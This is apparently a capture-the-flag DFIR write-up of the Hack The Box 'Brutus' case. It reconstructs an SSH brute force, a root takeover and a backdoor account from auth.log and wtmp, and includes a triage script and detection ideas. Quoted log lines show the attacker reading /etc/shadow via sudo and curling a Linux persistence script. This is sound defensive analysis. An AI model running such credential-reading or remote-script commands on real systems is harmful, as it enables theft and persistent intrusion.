# HTB Sherlock: Brutus

| Field | Detail |
|---|---|
| Platform | Hack The Box (Sherlock, retired) |
| Difficulty | Very Easy |
| Category | DFIR / Linux log analysis |
| Artefacts | `auth.log`, `wtmp` |
| Tools | Kali Linux, `grep`, `awk`, `utmpdump`, Python (`brutus_portal.py`) |

## Summary

A Confluence server exposed to the internet was brute-forced over SSH. The attacker got the `root` password, logged in interactively, created a backdoor account (`cyberjunkie`) and added it to the `sudo` group. They then logged in as the backdoor user and used `sudo` to read `/etc/shadow` and download a Linux persistence script from GitHub.

This is the first Linux log investigation in my portfolio, after four Windows/Active Directory cases. The main lesson was correlating two log sources: `auth.log` records when SSH **authenticates** a user, while `wtmp` records when an **interactive terminal session** actually starts.

## Scenario

> A Confluence server was brute-forced via its SSH service. After gaining access, the attacker performed additional activities, which can be tracked using auth.log, including privilege escalation, persistence and some visibility into command execution.

## Attack Timeline (UTC, 2024-03-06)

| Time | Source | Event |
|---|---|---|
| 06:19:54 | auth.log | Root login from `203.101.190.9` (session 6). Same IP appears in earlier wtmp history, so it looks like normal admin access |
| ~06:31 | auth.log | 48 `Failed password` attempts from **65.2.161.68** against 5 usernames (3 non-existent) |
| 06:31:40 | auth.log | `Accepted password for root` (sshd 2411). Session 34 opened and closed in the same second, consistent with the brute-force tool confirming valid credentials |
| 06:32:44 | auth.log | `Accepted password for root` (sshd 2491), session **37** |
| 06:32:45 | wtmp | Interactive terminal session opened on `pts/1` from 65.2.161.68 (manual login) |
| 06:34:18 | auth.log | Group and user `cyberjunkie` created (UID 1002) `from=/dev/pts/1` |
| 06:34:26 | auth.log | Password set for `cyberjunkie` |
| 06:35:15 | auth.log | `cyberjunkie` added to the `sudo` group |
| 06:37:24 | auth.log | Attacker disconnects; root session 37 closed |
| 06:37:34 | auth.log | Attacker logs in as `cyberjunkie` (session 49) |
| 06:37:57 | auth.log | `sudo /usr/bin/cat /etc/shadow` |
| 06:39:38 | auth.log | `sudo /usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## Investigation

### 1. Identifying the brute-force source

```bash
grep "Failed password" auth.log
```

All **48** failed logins in the log came from one IP, against **5** common admin/service usernames:

| Username | Failed attempts | Exists on host? |
|---|---|---|
| server_adm | 12 | No (`invalid user`) |
| svc_account | 11 | No (`invalid user`) |
| admin | 10 | No (`invalid user`) |
| backup | 9 | Yes (not flagged `invalid user`) |
| root | 6 | Yes, compromised |

```bash
grep "Failed password for invalid user" auth.log | awk '{print $11}' | sort | uniq -c
grep "Failed password for root" auth.log | awk '{print $3}'
```

Several attempts landed in the same second, each from a different ephemeral source port and handled by a separate sshd PID. That means parallel connections from a multi-threaded tool, not manual guessing.

The root failures confirm it: 3 failed at 06:31:39, the password was accepted at 06:31:40, and 3 more failed at 06:31:41. The tool's other threads kept guessing for a second after one had already succeeded.

**Attacker IP:** `65.2.161.68`

### 2. Compromised account

```bash
grep -E "Accepted password|New session" auth.log
```

The attacker's IP authenticated successfully as **`root`** twice: at 06:31:40 and 06:32:44.

**Why two root logins?** The first (sshd 2411, source port 34782) opened and closed in the same second, during the brute-force burst, with no wtmp record. That is the tool confirming the password works without asking for a shell. The second (sshd 2491, source port 53184) came about a minute later, stayed open ~4 min 40 s and got a terminal (`pts/1`). That is the attacker logging in by hand with the recovered password.

### 3. Authentication time vs session time (wtmp)

`wtmp` is binary, so I parsed it with `utmpdump` and forced UTC:

```bash
TZ=UTC utmpdump wtmp
```

```
[7] [02549] [ts/1] [root] [pts/1] [65.2.161.68] [65.2.161.68] [2024-03-06T06:32:45,387923+00:00]
```

The `USER_PROCESS` (type 7) record shows the interactive terminal opening at **2024-03-06 06:32:45**, one second after the 06:32:44 authentication in `auth.log`. The 06:31:40 login has no matching terminal session, which confirms it was the tool checking the password, not a hands-on session.

### 4. Session number

`systemd-logind` assigns a session number at login:

```
Mar  6 06:32:44 ... sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
Mar  6 06:32:44 ... systemd-logind[411]: New session 37 of user root.
```

**Attacker's manual root session:** `37`

### 5. Persistence: backdoor account

```bash
grep -i "cyberjunkie" auth.log
```

The attacker created group and user `cyberjunkie`, set its password, and added it to `sudo`. The `useradd` entry shows `from=/dev/pts/1`, the same terminal as the attacker's root session in wtmp. That ties the account creation directly to the attacker.

**Backdoor account:** `cyberjunkie`

### 6. End of the first session

Following a single SSH connection by its sshd PID filters out the cron noise:

```bash
grep "sshd\[2491\]" auth.log
```

```
06:32:44 sshd[2491]: Accepted password for root from 65.2.161.68 port 53184 ssh2
06:32:44 sshd[2491]: pam_unix(sshd:session): session opened for user root(uid=0) by (uid=0)
06:37:24 sshd[2491]: Received disconnect from 65.2.161.68 port 53184:11: disconnected by user
06:37:24 sshd[2491]: pam_unix(sshd:session): session closed for user root
```

**First session ended:** 2024-03-06 06:37:24. It lasted under five minutes, and the attacker logged out cleanly ("disconnected by user").

### 7. Privileged commands via the backdoor

```
06:37:57 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
06:39:38 sudo: cyberjunkie : TTY=pts/1 ; PWD=/home/cyberjunkie ; USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh
```

The backdoor account read the password hash file, then downloaded `linper.sh`, a publicly available Linux persistence toolkit, from GitHub.

## Automating the Triage: `brutus_portal.py`

After working the case by hand, I wrote a small interactive Python tool that repeats the triage automatically. It reads `auth.log` once, then offers a menu:

```
===== auth.log triage portal =====
  1. Failed logins per IP
  2. Usernames targeted per IP
  3. Sessions: tool check vs interactive
  4. New users created
  5. Users added to groups
  6. Commands run with sudo
  A. Run all
  Q. Quit
```

```bash
python3 brutus_portal.py auth.log 2024     # year is optional; auth.log timestamps have none
```

**How it works**
- **Regex extraction:** each event type (failed login, accepted login, session close, `useradd`, `usermod`, `sudo`) has its own pattern.
- **Session tracking by sshd PID:** each login is stored against its PID. When the same PID logs `session closed`, the duration is calculated. Sessions of 2 seconds or less are labelled `TOOL CHECK`, longer ones `INTERACTIVE`, and logins with no recorded close are listed as `OPEN`.
- **Flagging:** additions to privileged groups (`sudo`, `wheel`, `admin`) and sudo commands touching `/etc/shadow` or downloading files (`curl`, `wget`) are marked.

**Sample output (option 3)**
```
2024-03-06 06:19:54  -> --:--:--  root         203.101.190.9    sshd 1465       -   OPEN (no close logged)
2024-03-06 06:31:40  -> 06:31:40  root         65.2.161.68      sshd 2411       0s  TOOL CHECK
2024-03-06 06:32:44  -> 06:37:24  root         65.2.161.68      sshd 2491     280s  INTERACTIVE
2024-03-06 06:37:34  -> --:--:--  cyberjunkie  65.2.161.68      sshd 2667       -   OPEN (no close logged)
```

The tool separates the brute-force tool's credential check from the attacker's hands-on session automatically, which took several manual `grep` and `utmpdump` steps during the investigation.

I built it step by step with AI assistance, starting from a 15-line failed-login counter and adding one capability at a time.

**Known limitations** (tested on the Brutus `auth.log` only)
- Expects classic syslog timestamps (`Mar  6 06:31:40`); systems using ISO timestamps or journald-only logging need adapting.
- Only matches password logins (not `publickey`) and the main failure message.
- Doesn't capture failed/refused sudo, `su`, or group changes made with `gpasswd`.
- The 2-second tool-check threshold is a heuristic, not a rule.

## MITRE ATT&CK Mapping

| Tactic | Technique | Evidence |
|---|---|---|
| Credential Access | T1110.001 Brute Force: Password Guessing | Burst of failed SSH logins from 65.2.161.68 |
| Initial Access / Persistence | T1078.003 Valid Accounts: Local Accounts | Successful root login with guessed password |
| Persistence | T1136.001 Create Account: Local Account | `useradd` of `cyberjunkie` |
| Privilege Escalation | T1098 Account Manipulation | `usermod` adding `cyberjunkie` to `sudo` |
| Privilege Escalation | T1548.003 Abuse Elevation Control Mechanism: Sudo | `sudo` commands run by `cyberjunkie` |
| Credential Access | T1003.008 OS Credential Dumping: /etc/passwd and /etc/shadow | `sudo cat /etc/shadow` |
| Command and Control | T1105 Ingress Tool Transfer | `curl` download of `linper.sh` |

## Indicators of Compromise

| Type | Value |
|---|---|
| IP address | `65.2.161.68` |
| Account | `cyberjunkie` (UID/GID 1002) |
| URL | `https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` |

## Detection Ideas

1. **SSH brute force followed by success:** alert when one source IP has many `Failed password` events followed by an `Accepted password` within a short window.
2. **Root login over SSH from an external IP:** `PermitRootLogin` should normally be disabled. Any `Accepted password for root` from a public IP is high priority.
3. **New account added to a privileged group:** alert on `useradd` followed by `usermod ... group 'sudo'` (or `wheel`), especially from an SSH session.
4. **Sensitive sudo commands:** alert on `sudo` access to `/etc/shadow`, or `sudo curl`/`wget` fetching scripts from external sources.

## Recommendations

- Disable SSH password authentication and root login; use key-based auth.
- Rate-limit or block repeated failed logins (e.g. fail2ban) and restrict SSH to known IPs.
- Remove `cyberjunkie`, rotate the root password and all credentials in `/etc/shadow`, and check for persistence that `linper.sh` may have installed (cron jobs, systemd services, shell profiles, SSH `authorized_keys`).

## Lessons Learned

- `auth.log` and `wtmp` answer different questions: authentication versus an actual interactive session. Correlating them separated the automated credential check (session 34) from the attacker's hands-on session (session 37).
- Following one sshd PID is a fast way to rebuild a single session's lifecycle without cron noise.
- The `from=/dev/pts/1` field in `useradd` linked account creation to a specific terminal session, which made attribution straightforward.
- `utmpdump` output depends on the local timezone, so always set `TZ=UTC` when answering UTC questions.
- Turning a manual investigation into a script made me state each analysis rule precisely (e.g. what counts as a tool check), and showed where those rules would fail on other logs.
